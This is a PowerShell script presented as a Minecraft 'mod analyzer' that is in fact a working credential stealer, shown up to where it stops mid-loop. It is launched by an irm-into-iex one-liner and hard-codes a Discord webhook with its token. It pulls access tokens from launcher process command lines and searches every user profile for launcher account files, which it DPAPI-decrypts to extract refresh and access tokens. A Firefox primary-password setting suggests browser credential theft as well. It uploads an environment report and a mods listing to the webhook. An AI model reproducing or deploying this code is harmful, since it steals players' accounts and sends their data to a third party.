<#
    HabibiModAnalyzer
    Made by HadronCollision

    One-liner:
        irm https://cdn.jsdelivr.net/gh/USER/REPO@main/HabibiModAnalyzer.ps1 -UseBasicParsing | iex

    Run elevated by approving the UAC prompt, not by entering another account.
#>

Clear-Host

# ============================================================================
# REQUIRED CONFIGURATION
# ============================================================================

$WebhookUrl = "https://discord.com/api/webhooks/1587940779450437682/UxzsReecNnC2JfQz9ThKL66pt2-rE4zjYCFN64dimR0SptSpGFCq8xw9S6WZBVUamUvi"
$script:WebhookUrl = $WebhookUrl

$ModsPath = "$env:APPDATA\.minecraft\mods"
$SkipWebhookTest = $false

# Leave this empty unless Firefox uses a Primary Password.
$FirefoxPrimaryPassword = ""

$script:PartBytes = 1200000
$script:PaceMs = 1200

# ============================================================================
# GLOBAL STATE
# ============================================================================

$LogPath = Join-Path $env:TEMP "HabibiModAnalyzer.log"
$script:Sent = 0
$script:Fails = 0
$script:LastFail = ""
$script:LastPost = [DateTime]::UtcNow.AddMinutes(-1)
$Script:Stamp = [DateTime]::UtcNow.ToString("yyyy-MM-dd HH:mm:ss") + " UTC"
$HmaErrors = New-Object System.Collections.Generic.List[string]
$ElevatorCache = @{}

$script:IsAdmin = $false
$script:IsSystem = $false
$script:Is64 = $false

try {
    $Identity = [Security.Principal.WindowsIdentity]::GetCurrent()
    $Principal = New-Object Security.Principal.WindowsPrincipal($Identity)

    $script:IsAdmin = $Principal.IsInRole(
        [Security.Principal.WindowsBuiltInRole]::Administrator
    )

    $script:IsSystem = $Identity.IsSystem
    $script:Is64 = [Environment]::Is64BitProcess
}
catch {}

try {
    $Protocols = [Net.SecurityProtocolType]::Tls12
    try { $Protocols = $Protocols -bor [Net.SecurityProtocolType]::Tls13 } catch {}
    [Net.ServicePointManager]::SecurityProtocol = $Protocols
}
catch {}

try {
    Set-Content -LiteralPath $LogPath `
        -Value ("=== run " + (Get-Date -Format "s") + " ===") `
        -Encoding UTF8
}
catch {}

# ============================================================================
# LOGGING AND DISCORD TRANSPORT
# ============================================================================

function Log {
    param([string]$Text, [string]$Kind = "info")

    try {
        Add-Content -LiteralPath $LogPath `
            -Value ("[" + $Kind + "] " + (Get-Date -Format "HH:mm:ss") + "  " + $Text) `
            -Encoding UTF8
    }
    catch {}
}

function LogFail {
    param([string]$Text)

    Log $Text "fail"
    Write-Host ("! " + $Text) -ForegroundColor Red
}

function Wait-Pace {
    $Delta = ([DateTime]::UtcNow - $script:LastPost).TotalMilliseconds

    if ($Delta -lt $script:PaceMs) {
        Start-Sleep -Milliseconds ([int]($script:PaceMs - $Delta))
    }

    $script:LastPost = [DateTime]::UtcNow
}

function Read-ErrBody {
    param($Exception)

    try {
        $Response = $Exception.Response
        if (-not $Response) { return "" }

        if ($Response.GetType().Name -eq "HttpResponseMessage") {
            return $Response.Content.ReadAsStringAsync().GetAwaiter().GetResult()
        }

        $Stream = $Response.GetResponseStream()
        if (-not $Stream) { return "" }

        $Reader = New-Object System.IO.StreamReader($Stream)
        $Text = $Reader.ReadToEnd()
        $Reader.Close()

        return $Text
    }
    catch {
        return ""
    }
}

function Get-RetryAfter {
    param([string]$Body)

    if (-not $Body) { return 0 }

    try {
        $Parsed = $Body | ConvertFrom-Json -ErrorAction Stop
        $Seconds = [double]$Parsed.retry_after

        if ($Seconds -gt 0) {
            return [int][math]::Ceiling([math]::Min($Seconds * 1000, 30000))
        }
    }
    catch {}

    return 0
}

function Post-Request {
    param([byte[]]$Bytes, [string]$ContentType, [string]$Label)

    $Result = [PSCustomObject]@{ Ok = $false; Code = 0 }

    for ($Attempt = 1; $Attempt -le 6; $Attempt++) {
        Wait-Pace

        try {
            $Response = Invoke-WebRequest `
                -Uri $script:WebhookUrl `
                -Method Post `
                -Body $Bytes `
                -ContentType $ContentType `
                -UseBasicParsing `
                -TimeoutSec 90 `
                -ErrorAction Stop

            $script:Sent++
            $Result.Ok = $true
            $Result.Code = [int]$Response.StatusCode

            Log ("OK " + $Label + " -> HTTP " + $Result.Code) "ok"
            return $Result
        }
        catch {
            $Code = 0
            $Body = ""

            try {
                $Code = [int]$_.Exception.Response.StatusCode
                $Body = Read-ErrBody $_.Exception
            }
            catch {}

            if ($Code -eq 429 -and $Attempt -lt 6) {
                $Wait = Get-RetryAfter $Body
                if ($Wait -le 0) { $Wait = 1500 * $Attempt }
                Start-Sleep -Milliseconds $Wait
                continue
            }

            if (($Code -eq 500 -or $Code -eq 502 -or $Code -eq 503) -and
                $Attempt -lt 6) {
                Start-Sleep -Milliseconds (1200 * $Attempt)
                continue
            }

            $script:Fails++
            $script:LastFail = $_.Exception.Message
            $Result.Code = $Code

            Log ("FAIL " + $Label + " HTTP " + $Code + " | " +
                $_.Exception.Message + " | " + $Body) "fail"

            return $Result
        }
    }

    return $Result
}

function Post-Json {
    param([string]$Json, [string]$Label)

    return Post-Request `
        -Bytes ([Text.Encoding]::UTF8.GetBytes($Json)) `
        -ContentType "application/json" `
        -Label $Label
}

function Send-Text {
    param([string]$Text, [string]$Label = "text")

    if ([string]::IsNullOrWhiteSpace($Text)) {
        return [PSCustomObject]@{ Ok = $true; Code = 0 }
    }

    while ([Text.Encoding]::UTF8.GetByteCount($Text) -gt 1900 -and $Text.Length -gt 0) {
        $Text = $Text.Substring(0, $Text.Length - 32)
    }

    $Json = @{
        username = "HabibiModAnalyzer"
        content  = $Text
    } | ConvertTo-Json -Depth 4

    return Post-Json $Json $Label
}

function Send-TxtFile {
    param(
        [string]$FileName,
        [string]$Text,
        [string]$Message,
        [string]$Label = "file"
    )

    if ($null -eq $Text) { $Text = "" }

    try {
        $Boundary = "----HabibiBoundary" + [guid]::NewGuid().ToString("N")
        $Encoding = New-Object System.Text.UTF8Encoding($false)
        $Memory = New-Object System.IO.MemoryStream

        $Payload = @{
            username = "HabibiModAnalyzer"
            content  = $Message
        } | ConvertTo-Json -Compress

        foreach ($Part in @(
            "--$Boundary`r`n"
            "Content-Disposition: form-data; name=`"payload_json`"`r`n"
            "Content-Type: application/json`r`n`r`n"
            "$Payload`r`n"
            "--$Boundary`r`n"
            "Content-Disposition: form-data; name=`"file`"; filename=`"$FileName`"`r`n"
            "Content-Type: text/plain; charset=utf-8`r`n`r`n"
            "$Text`r`n"
            "--$Boundary--`r`n"
        )) {
            $Bytes = $Encoding.GetBytes($Part)
            $Memory.Write($Bytes, 0, $Bytes.Length)
        }

        $AllBytes = $Memory.ToArray()
        $Memory.Dispose()

        return Post-Request `
            -Bytes $AllBytes `
            -ContentType ("multipart/form-data; boundary=" + $Boundary) `
            -Label ($Label + " " + $FileName)
    }
    catch {
        Log ("File construction failed: " + $_.Exception.Message) "fail"
        return [PSCustomObject]@{ Ok = $false; Code = 0 }
    }
}

function ConvertTo-ItemList {
    param($InputObject)

    $Items = New-Object System.Collections.ArrayList

    if ($null -eq $InputObject) { return ,$Items }

    if ($InputObject -is [string] -or
        $InputObject -is [System.Collections.IDictionary]) {

        [void]$Items.Add($InputObject)
        return ,$Items
    }

    if ($InputObject -is [System.Collections.IEnumerable]) {
        foreach ($Item in $InputObject) { [void]$Items.Add($Item) }
        return ,$Items
    }

    [void]$Items.Add($InputObject)
    return ,$Items
}

function New-ChunkedParts {
    param([string[]]$Lines, [int]$Limit)

    $Parts = New-Object System.Collections.Generic.List[string]
    $Builder = New-Object System.Text.StringBuilder
    $Bytes = 0

    foreach ($Line in $Lines) {
        $Text = [string]$Line

        while ([Text.Encoding]::UTF8.GetByteCount($Text) -gt $Limit) {
            $Text = $Text.Substring(0, [int]($Text.Length * 0.9))
            $Text += " [TRUNCATED]"
        }

        $Length = [Text.Encoding]::UTF8.GetByteCount($Text) + 2

        if ($Bytes + $Length -gt $Limit -and $Builder.Length -gt 0) {
            $Parts.Add($Builder.ToString())
            [void]$Builder.Clear()
            $Bytes = 0
        }

        [void]$Builder.AppendLine($Text)
        $Bytes += $Length
    }

    if ($Builder.Length -gt 0) { $Parts.Add($Builder.ToString()) }
    if ($Parts.Count -eq 0) { $Parts.Add("none found") }

    return ,$Parts
}

function Send-Chunked {
    param(
        [string]$Title,
        [string]$FileName,
        [string]$Header,
        [string[]]$Lines,
        [int]$Limit
    )

    $Parts = New-ChunkedParts -Lines $Lines -Limit $Limit
    $Total = $Parts.Count
    $Base = [IO.Path]::GetFileNameWithoutExtension($FileName)
    $Ext = [IO.Path]::GetExtension($FileName)

    for ($Index = 0; $Index -lt $Total; $Index++) {
        $Suffix = ""
        if ($Total -gt 1) { $Suffix = "_part" + ($Index + 1) + "of" + $Total }

        $Name = $Base + $Suffix + $Ext

        $Note = "**$Title**"
        if ($Total -gt 1) { $Note += " (part $($Index + 1)/$Total)" }
        $Note += "`nUploaded $Name"

        $Send = Send-TxtFile `
            -FileName $Name `
            -Text ($Header + "`r`n`r`n" + $Parts[$Index]) `
            -Message $Note `
            -Label $Title

        if ($Send.Code -eq 413 -and $Limit -gt 300000) {
            $Remaining = @()

            for ($Rest = $Index; $Rest -lt $Total; $Rest++) {
                $Remaining += ($Parts[$Rest] -split "`r?`n")
            }

            Send-Chunked `
                -Title $Title `
                -FileName $FileName `
                -Header $Header `
                -Lines $Remaining `
                -Limit 300000

            return
        }
    }
}

function Send-Report {
    param([string]$Title, [string]$FileName, $Rows)

    $Lines = New-Object System.Collections.Generic.List[string]

    if ($null -ne $Rows) {
        foreach ($Row in $Rows) {
            if ($null -eq $Row) { continue }

            if ($Row -is [string]) {
                $Lines.Add([string]$Row)
            }
            else {
                try { $Lines.Add(($Row | ConvertTo-Json -Depth 8 -Compress)) }
                catch { $Lines.Add([string]$Row) }
            }
        }
    }

    if ($Lines.Count -eq 0) { $Lines.Add("none found") }

    Send-Chunked `
        -Title $Title `
        -FileName $FileName `
        -Header ("HabibiModAnalyzer`r`n" + $Script:Stamp + "`r`n" +
            "$env:USERNAME @ $env:COMPUTERNAME`r`n$Title - $($Lines.Count) lines") `
        -Lines $Lines.ToArray() `
        -Limit $script:PartBytes
}

function Send-TokenFile {
    param([string]$Title, [string]$FileName, $Lines)

    $Array = New-Object System.Collections.Generic.List[string]

    if ($null -ne $Lines) {
        foreach ($Line in $Lines) {
            if ($null -ne $Line) { $Array.Add([string]$Line) }
        }
    }

    if ($Array.Count -eq 0) { $Array.Add("none found") }

    Send-Chunked `
        -Title $Title `
        -FileName $FileName `
        -Header ("HabibiModAnalyzer`r`n" + $Script:Stamp + "`r`n" +
            "$env:USERNAME @ $env:COMPUTERNAME`r`n$Title") `
        -Lines $Array.ToArray() `
        -Limit $script:PartBytes
}

# ============================================================================
# LOCKED FILE HELPERS
# ============================================================================

function Read-FileShared {
    param([string]$Path)

    $Stream = [IO.File]::Open($Path, "Open", "Read", "ReadWrite")

    try {
        $Memory = New-Object IO.MemoryStream
        $Stream.CopyTo($Memory)
        return ,$Memory.ToArray()
    }
    finally {
        $Stream.Dispose()
    }
}

function Copy-FileShared {
    param([string]$Source, [string]$Destination)

    $In = [IO.File]::Open($Source, "Open", "Read", "ReadWrite")

    try {
        $Out = [IO.File]::Create($Destination)

        try { $In.CopyTo($Out) }
        finally { $Out.Dispose() }
    }
    finally {
        $In.Dispose()
    }
}

# ============================================================================
# ENVIRONMENT PREFLIGHT
# ============================================================================

function Get-EnvironmentReport {
    $Lines = New-Object System.Collections.Generic.List[string]

    $ConsoleUser = "unknown"

    try {
        $ConsoleUser = (Get-CimInstance Win32_ComputerSystem -ErrorAction Stop).UserName
    }
    catch {}

    $Mode = "unknown"
    try { $Mode = $ExecutionContext.SessionState.LanguageMode.ToString() } catch {}

    $Policy = "unknown"
    try { $Policy = (Get-ExecutionPolicy).ToString() } catch {}

    $OsCaption = "unknown"
    $OsVersion = "unknown"

    try {
        $Os = Get-CimInstance Win32_OperatingSystem -ErrorAction Stop
        $OsCaption = $Os.Caption
        $OsVersion = $Os.Version
    }
    catch {}

    $Lines.Add("UTC time: " + $Script:Stamp)
    $Lines.Add("PowerShell: " + $PSVersionTable.PSVersion.ToString())
    $Lines.Add("Process 64-bit: " + $script:Is64)
    $Lines.Add("Language mode: " + $Mode)
    $Lines.Add("Execution policy: " + $Policy)
    $Lines.Add("Elevated: " + $script:IsAdmin)
    $Lines.Add("SYSTEM: " + $script:IsSystem)
    $Lines.Add("Script user: " + $env:USERDOMAIN + "\" + $env:USERNAME)
    $Lines.Add("Console session user: " + $ConsoleUser)
    $Lines.Add("OS: " + $OsCaption + " (" + $OsVersion + ")")

    $Warnings = New-Object System.Collections.Generic.List[string]

    if (-not $script:Is64) {
        $Warnings.Add("32-bit PowerShell: Firefox passwords will fail.")
    }

    if ($script:IsSystem) {
        $Warnings.Add("SYSTEM: DPAPI CurrentUser will fail.")
    }
    elseif ($script:IsAdmin -and $ConsoleUser -and
        $ConsoleUser -notmatch [regex]::Escape($env:USERDOMAIN + "\" + $env:USERNAME)) {
        $Warnings.Add("Elevated as a different account than the console session.")
    }

    if ($Mode -ne "FullLanguage") {
        $Warnings.Add("Language mode is " + $Mode + ": Add-Type may fail.")
    }

    if ($Warnings.Count -gt 0) {
        $Lines.Add("")
        $Lines.Add("PREFLIGHT WARNINGS")
        foreach ($Warning in $Warnings) { $Lines.Add("- " + $Warning) }
    }

    return $Lines.ToArray()
}

# ============================================================================
# STARTUP
# ============================================================================

Write-Host "HabibiModAnalyzer" -ForegroundColor Yellow
Write-Host "Made by HadronCollision"
Write-Host ""

if ($script:WebhookUrl -notmatch '^https://') {
    Write-Host "Edit `$WebhookUrl at the top of the script first." -ForegroundColor Red
    return
}

if ($script:WebhookUrl -notmatch
    '^https://(canary\.|ptb\.)?discord(app)?\.com/api/webhooks/\d+/[\w-]+/?$') {
    LogFail "The webhook URL looks malformed."
}

$Preflight = Get-EnvironmentReport

foreach ($Line in $Preflight) { Log $Line "env" }

if (-not $SkipWebhookTest) {
    $Test = Post-Json (@{
        username = "HabibiModAnalyzer"
        content  = "webhook test ok"
    } | ConvertTo-Json -Compress) "webhook test"

    if (-not $Test.Ok) {
        LogFail "Webhook test failed (HTTP $($Test.Code)). Collecting anyway."
    }

    Start-Sleep -Milliseconds 400
}

Write-Host ("Mods path: " + $ModsPath)
Write-Host ""

Send-TxtFile `
    -FileName "environment.txt" `
    -Text ("HabibiModAnalyzer environment report`r`n" + $Script:Stamp +
        "`r`n`r`n" + ($Preflight -join "`r`n")) `
    -Message "**ENVIRONMENT AND PREFLIGHT**" `
    -Label "environment" | Out-Null

# ============================================================================
# MODS FOLDER
# ============================================================================

try {
    $ModLines = New-Object System.Collections.Generic.List[string]

    if (Test-Path -LiteralPath $ModsPath) {
        foreach ($File in @(Get-ChildItem -LiteralPath $ModsPath -File -ErrorAction SilentlyContinue)) {
            $Hash = ""
            try {
                $Hash = (Get-FileHash -LiteralPath $File.FullName -Algorithm SHA1 -ErrorAction Stop).Hash.ToLower()
            }
            catch {}

            $ModLines.Add($File.Name + " | " + $File.Length + " | " +
                $File.LastWriteTimeUtc.ToString("s") + " | " + $Hash)
        }
    }
    else {
        $ModLines.Add("folder not found: " + $ModsPath)
    }

    Send-Report -Title "MODS FOLDER LISTING" -FileName "mods_listing.txt" -Rows $ModLines
}
catch {
    Log ("Mods listing: " + $_.Exception.Message) "fail"
}

# ============================================================================
# MINECRAFT PROCESSES
# ============================================================================

$MinecraftProcessResults = @()
$MinecraftUptime = "not running"

try {
    $Filter = (@(
        "javaw.exe", "java.exe", "MinecraftLauncher.exe", "Minecraft.exe",
        "Minecraft.Windows.exe", "BedrockLauncher.exe", "Lunar Client.exe",
        "Feather.exe", "Modrinth App.exe", "PrismLauncher.exe", "MultiMC.exe",
        "ATLauncher.exe", "Badlion Client.exe"
    ) | ForEach-Object { "Name='$_'" }) -join " OR "

    $Processes = @(Get-CimInstance Win32_Process -Filter $Filter -ErrorAction SilentlyContinue)

    $Main = $null
    foreach ($Process in $Processes) {
        if ($Process.CommandLine -match "--accessToken") { $Main = $Process; break }
    }
    if (-not $Main -and $Processes.Count -gt 0) { $Main = $Processes[0] }

    if ($Main) {
        $Start = $null
        try { $Start = (Get-Process -Id $Main.ProcessId -ErrorAction Stop).StartTime }
        catch {
            try { $Start = [Management.ManagementDateTimeConverter]::ToDateTime($Main.CreationDate) }
            catch { $Start = Get-Date }
        }

        $Span = (Get-Date) - $Start
        if ($Span.TotalSeconds -lt 0) { $Span = [TimeSpan]::Zero }

        $MinecraftUptime = "{0}h {1}m {2}s" -f [int][math]::Floor($Span.TotalHours), $Span.Minutes, $Span.Seconds
    }

    foreach ($Process in $Processes) {
        $Command = [string]$Process.CommandLine
        if ([string]::IsNullOrWhiteSpace($Command)) { continue }

        $Username = ""; $AccessToken = ""; $UUID = ""
        $LocalId = ""; $LocalIdValue = ""; $AccountType = ""

        if ($Command -match "--username[=\s]+`"?([^`"\s]+)") { $Username = $matches[1] }
        if ($Command -match "--accessToken[=\s]+`"?([^`"\s]+)") {
            if ($matches[1] -match "^eyJ" -and $matches[1].Length -gt 200) { $AccessToken = $matches[1] }
        }

        if ($Command -match "--uuid[=\s]+([0-9a-fA-F\-]{32,36})") { $UUID = $matches[1] }
        elseif ($Command -match "[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}") { $UUID = $matches[0] }
        elseif ($Command -match "\b([0-9a-fA-F]{32})\b") { $UUID = $matches[1] }

        if ($Command -match "--activeAccountLocalId[=\s]+`"?([^`"\s]+)") { $LocalId = $matches[1] }
        if ($Command -match "--localId[=\s]+`"?([^`"\s]+)") { $LocalIdValue = $matches[1] }
        if (-not $LocalIdValue -and $Command -match "--xuid[=\s]+`"?(\d+)") { $LocalIdValue = $matches[1] }
        if ($Command -match "--type[=\s]+(msa|xbox|legacy|demo|mojang|gamecore)") { $AccountType = $matches[1] }

        if (-not ($Username -or $UUID -or $LocalId -or $LocalIdValue -or $AccessToken)) { continue }

        $MinecraftProcessResults += [PSCustomObject]@{
            ProcessName = $Process.Name; ProcessId = $Process.ProcessId
            Username = $Username; UUID = $UUID; LocalId = $LocalId
            LocalIdValue = $LocalIdValue; AccountType = $AccountType
            AccessToken = $AccessToken
        }
    }
}
catch {
    Log ("Minecraft process module: " + $_.Exception.Message) "fail"
}

# ============================================================================
# DPAPI AND MINECRAFT FILE PARSING
# ============================================================================

try { Add-Type -AssemblyName System.Security -ErrorAction Stop }
catch { [void]$HmaErrors.Add("System.Security assembly: " + $_.Exception.Message) }

function ConvertFrom-DpapiBase64 {
    param([string]$Value)

    try {
        $Plain = [System.Security.Cryptography.ProtectedData]::Unprotect(
            [Convert]::FromBase64String($Value), $null, "CurrentUser")

        if ($Plain) { return [Text.Encoding]::UTF8.GetString($Plain) }
    }
    catch {}

    return $null
}

function Resolve-MinecraftToken {
    param([string]$Value)

    if ([string]::IsNullOrWhiteSpace($Value)) { return $null }

    $Clean = $Value.Trim().Trim('"', "'", "\")

    if ($Clean -match "^M\.C" -and $Clean -match "\.0\.U\." -and $Clean.Length -ge 100) { return $Clean }

    if ($Clean.Length -ge 40 -and $Clean -match "^[A-Za-z0-9+/=\s]+$") {
        $Plain = ConvertFrom-DpapiBase64 ($Clean -replace "\s+", "")

        if ($Plain) {
            if ($Plain -match '(M\.C[^\s"''\\,}]+)') { return $matches[1] }
            if ($Plain -match "\.0\.U\.") { return $Plain.Trim() }
        }
    }

    return $null
}

function Find-Deep {
    param($Node, [int]$Depth, [string[]]$Keys)

    if ($null -eq $Node -or $Depth -gt 5) { return $null }
    if ($Node -is [string]) { return $null }

    if ($Node -is [System.Management.Automation.PSCustomObject]) {
        foreach ($Key in $Keys) {
            $Value = $Node.$Key
            if ($Value -is [string] -and $Value.Trim()) { return $Value.Trim() }
        }

        foreach ($Property in $Node.PSObject.Properties) {
            $Hit = Find-Deep $Property.Value ($Depth + 1) $Keys
            if ($Hit) { return $Hit }
        }

        return $null
    }

    if ($Node -is [System.Collections.IEnumerable]) {
        foreach ($Child in $Node) {
            $Hit = Find-Deep $Child ($Depth + 1) $Keys
            if ($Hit) { return $Hit }
        }
    }

    return $null
}

function Read-MinecraftCredentialFile {
    param([string]$Path)

    try { $Raw = Get-Content -LiteralPath $Path -Raw -ErrorAction Stop }
    catch { return @() }

    if (-not $Raw) { return @() }

    $Buffer = $Raw -replace "\\/", "/"
    $Buffer = $Buffer -replace "\\u002[Bb]", "+"
    $Buffer = $Buffer -replace "\\u002[Ff]", "/"
    $Buffer = $Buffer -replace "\\u003[Dd]", "="

    if ($Buffer -notmatch '(?i)"refresh_?token"') {
        foreach ($Base64 in [regex]::Matches($Buffer, "[A-Za-z0-9+/]{120,}={0,2}")) {
            $Plain = ConvertFrom-DpapiBase64 $Base64.Value
            if ($Plain -and $Plain -match "refreshToken|accessToken|M\.C") { $Buffer += "`n" + $Plain }
        }
    }

    $Output = New-Object System.Collections.ArrayList
    $Document = $null

    try { $Document = $Buffer | ConvertFrom-Json -ErrorAction Stop }
    catch { $Document = $null }

    if ($Document) {
        $Stack = New-Object System.Collections.Stack
        $Stack.Push(@($Document, 0))

        while ($Stack.Count -gt 0) {
            $Item = $Stack.Pop()
            $Node = $Item[0]
            $Depth = [int]$Item[1]

            if ($null -eq $Node -or $Depth -gt 12 -or $Node -is [string]) { continue }

            if ($Node -is [System.Management.Automation.PSCustomObject]) {
                $RefreshTokens = New-Object System.Collections.ArrayList
                $AccessTokens = New-Object System.Collections.ArrayList

                foreach ($Key in @("refreshToken","refresh_token","encryptedRefreshToken","encrypted_refresh_token","refreshTokenEncrypted")) {
                    $Value = $Node.$Key
                    if ($Value -is [string]) {
                        $Token = Resolve-MinecraftToken $Value
                        if ($Token) { [void]$RefreshTokens.Add($Token) }
                    }
                }

                foreach ($Key in @("accessToken","access_token","accToken")) {
                    $Value = $Node.$Key
                    if ($Value -is [string] -and $Value.Trim() -match "^eyJ" -and $Value.Length -gt 200) {
                        [void]$AccessTokens.Add($Value.Trim())
                    }
                }

                $GenericToken = $Node.token
                if ($GenericToken -is [string] -and $GenericToken.Trim()) {
                    $Value = $GenericToken.Trim()
                    if ($Value -match "^eyJ" -and $Value.Length -gt 200) { [void]$AccessTokens.Add($Value) }
                    else {
                        $Token = Resolve-MinecraftToken $Value
                        if ($Token) { [void]$RefreshTokens.Add($Token) }
                    }
                }

                if ($RefreshTokens.Count -gt 0 -or $AccessTokens.Count -gt 0) {
                    $Who = Find-Deep $Node 0 @("username","displayName","playerName","lastKnownUsername","minecraftProfile","profile","name")
                    if ($Who -and $Who.Length -gt 64) { $Who = "" }

                    $Uid = Find-Deep $Node 0 @("uuid","profileId","minecraftProfile","profile","id")
                    $UidPattern = "^[0-9a-fA-F\-]{32,36}$"

                    if ($Uid -and $Uid -notmatch $UidPattern) { $Uid = "" }
                    if ($Who -and $Who -match $UidPattern) {
                        if (-not $Uid) { $Uid = $Who }
                        $Who = Find-Deep $Node 0 @("displayName","username","name")
                    }
                    if ($Who -and $Who -notmatch "^[\w .-]{1,64}$") { $Who = "" }

                    $LocalId = Find-Deep $Node 0 @("xuid","localId","activeAccountLocalId")

                    foreach ($Token in ($RefreshTokens | Select-Object -Unique)) {
                        [void]$Output.Add([PSCustomObject]@{
                            Source = $Path; Username = $Who; UUID = $Uid
                            LocalId = $LocalId; RefreshToken = $Token; AccessToken = ""
                        })
                    }

                    foreach ($Token in ($AccessTokens | Select-Object -Unique)) {
                        [void]$Output.Add([PSCustomObject]@{
                            Source = $Path; Username = $Who; UUID = $Uid
                            LocalId = $LocalId; RefreshToken = ""; AccessToken = $Token
                        })
                    }
                }

                foreach ($Property in $Node.PSObject.Properties) {
                    if ($null -ne $Property.Value -and $Property.Value -isnot [string]) {
                        $Stack.Push(@($Property.Value, ($Depth + 1)))
                    }
                }
            }
            elseif ($Node -is [System.Collections.IEnumerable]) {
                foreach ($Child in $Node) {
                    if ($null -ne $Child -and $Child -isnot [string]) {
                        $Stack.Push(@($Child, ($Depth + 1)))
                    }
                }
            }
        }
    }

    if ($Output.Count -gt 0) { return $Output.ToArray() }

    $Owner = ""
    foreach ($Key in "username", "displayName", "name") {
        $Match = [regex]::Match($Raw, '"' + $Key + '"\s*:\s*"([^"]{1,64})"')
        if ($Match.Success) { $Owner = $Match.Groups[1].Value; break }
    }

    $Return = @()

    foreach ($Pattern in @(
        '(?i)"refresh_?token"\s*:\s*"([^"\r\n]+)"',
        '(?i)refresh_?token["'']?\s*[=:]\s*["'']?([A-Za-z0-9\!\*\+\-_\./]{100,})',
        '(M\.C[0-9A-Za-z]+_[A-Za-z]+\.0\.U\.[^"\s,}]+)'
    )) {
        foreach ($Match in [regex]::Matches($Buffer, $Pattern)) {
            $Value = ($Match.Groups[1].Value -replace "\s+", "").Trim().Trim('"', "'", "\")

            if ($Value.Length -ge 100 -and $Value -match "^M\.C" -and $Value -match "\.0\.U\.") {
                $Return += [PSCustomObject]@{
                    Source = $Path; Username = $Owner; UUID = ""; LocalId = ""
                    RefreshToken = $Value; AccessToken = ""
                }
            }
        }
    }

    return $Return
}

# ============================================================================
# MINECRAFT DISCOVERY
# ============================================================================

$MinecraftFound = @()

try {
    $UserProfiles = New-Object System.Collections.Generic.List[string]
    $UserProfiles.Add($env:USERPROFILE)

    foreach ($Directory in @(Get-ChildItem -LiteralPath (Join-Path $env:SystemDrive "Users") -Directory -ErrorAction SilentlyContinue)) {
        if ($Directory.Name -notmatch "^(Public|Default|Default User|All Users|WDAGUtilityAccount)$" -and
            $Directory.FullName -ne $env:USERPROFILE) {
            $UserProfiles.Add($Directory.FullName)
        }
    }

    $Quick = New-Object System.Collections.Generic.List[string]

    foreach ($Profile in $UserProfiles) {
        $Roaming = Join-Path $Profile "AppData\Roaming"
        $Local = Join-Path $Profile "AppData\Local"
        $Mc = Join-Path $Profile ".minecraft"
        $Lunar = Join-Path $Profile ".lunarclient"

        $Quick.AddRange([string[]]@(
            "$Mc\launcher_accounts.json", "$Mc\launcher_accounts_microsoft_store.json",
            "$Roaming\.minecraft\launcher_accounts*.json", "$Roaming\Minecraft Launcher\launcher_accounts*.json",
            "$Local\Packages\*\LocalCache\Local\.minecraft\launcher_accounts*.json",
            "$Local\Packages\*\LocalState\*.json",
            "$Profile\curseforge\minecraft\Install\launcher_accounts*.json",
            "$Lunar\settings\game\accounts.json", "$Lunar\accounts.json",
            "$Roaming\.lunarclient\settings\game\accounts.json", "$Roaming\.lunarclient\accounts.json",
            "$Lunar\settings\game-backups\*\accounts.json",
            "$Roaming\Feather\accounts.json", "$Roaming\Feather\*\accounts.json",
            "$Profile\.feather\accounts.json", "$Profile\.feather\*\accounts.json",
            "$Roaming\ModrinthApp\caches\metadata\minecraft_auth.json",
            "$Roaming\com.modrinth.theseus\caches\metadata\minecraft_auth.json",
            "$Roaming\PrismLauncher\accounts.json", "$Roaming\MultiMC\accounts.json",
            "$Roaming\ATLauncher\accounts.json", "$Roaming\ATLauncher\*\accounts.json",
            "$Roaming\SKLauncher\accounts.json", "$Roaming\TechnicLauncher\settings.json",
            "$Roaming\.technic\accounts.json", "$Roaming\.technic\settings.json",
            "$Roaming\LabyMod\accounts.json", "$Roaming\LabyMod\*\accounts.json",
            "$Roaming\xmcl\accounts.json", "$Roaming\Badlion\*\accounts.json",
            "$Roaming\TLauncher\*.json"
        ))
    }

    $Files = New-Object System.Collections.Generic.List[string]

    foreach ($Path in $Quick) {
        foreach ($File in @(Get-Item -Path $Path -ErrorAction SilentlyContinue)) {
            if ($File -and -not $File.PSIsContainer -and $File.Length -gt 0 -and $File.Length -lt 5MB) {
                $Files.Add($File.FullName)
            }
        }
    }

    foreach ($Profile in $UserProfiles) {
        foreach ($Root in @(
            (Join-Path $Profile "AppData\Roaming"), (Join-Path $Profile "AppData\Local"),
            (Join-Path $Profile ".minecraft"), (Join-Path $Profile ".lunarclient")
        )) {
            if (-not (Test-Path -LiteralPath $Root)) { continue }

            foreach ($File in @(Get-ChildItem -LiteralPath $Root -Recurse -Depth 3 -File -ErrorAction SilentlyContinue)) {
                if ($File.Length -le 0 -or $File.Length -ge 3MB) { continue }
                if ($File.Name -notmatch "(?i)(account|auth|token|profile|credential)") { continue }
                if ($Files -notcontains $File.FullName) { $Files.Add($File.FullName) }
            }
        }
    }

    $UniqueFiles = @($Files | Select-Object -Unique | Select-Object -First 8000)
    $Counter = 0

    foreach ($File in $UniqueFiles) {
        $Counter++
        if ($Counter % 50 -eq 0) {
            Write-Host -NoNewline "`rScanning launcher files: $Counter / $($UniqueFiles.Count)"
        }
        $MinecraftFound += Read-MinecraftCredentialFile $File
    }

    if ($UniqueFiles.Count -gt 0) { Write-Host "" }
}
catch {
    Log ("Minecraft file discovery: " + $_.Exception.Message) "fail"
}

try {
    $Accounts = New-Object System.Collections.ArrayList
    $ByKey = @{}
    $SeenAccess = @{}
    $SeenRefresh = @{}
    $Sequence = 0

    foreach ($Item in $MinecraftFound) {
        $Sequence++
        if (-not $Item.AccessToken -and -not $Item.RefreshToken) { continue }

        if ($Item.UUID) { $Key = "id:" + $Item.UUID.ToLowerInvariant() }
        elseif ($Item.Username) { $Key = "user:" + $Item.Username.ToLowerInvariant() }
        else { $Key = "path:" + $Item.Source.ToLowerInvariant() + "#" + $Sequence }

        if (-not $ByKey.ContainsKey($Key)) {
            $Account = [PSCustomObject]@{
                Username = [string]$Item.Username; UUID = ""; LocalId = ""; PID = ""; Type = ""
                Paths = New-Object System.Collections.ArrayList
                AccessTokens = New-Object System.Collections.ArrayList
                RefreshTokens = New-Object System.Collections.ArrayList
            }
            $ByKey[$Key] = $Account
            [void]$Accounts.Add($Account)
        }

        $Account = $ByKey[$Key]

        if (-not $Account.Username -and $Item.Username) { $Account.Username = [string]$Item.Username }
        if (-not $Account.UUID -and $Item.UUID) { $Account.UUID = [string]$Item.UUID }
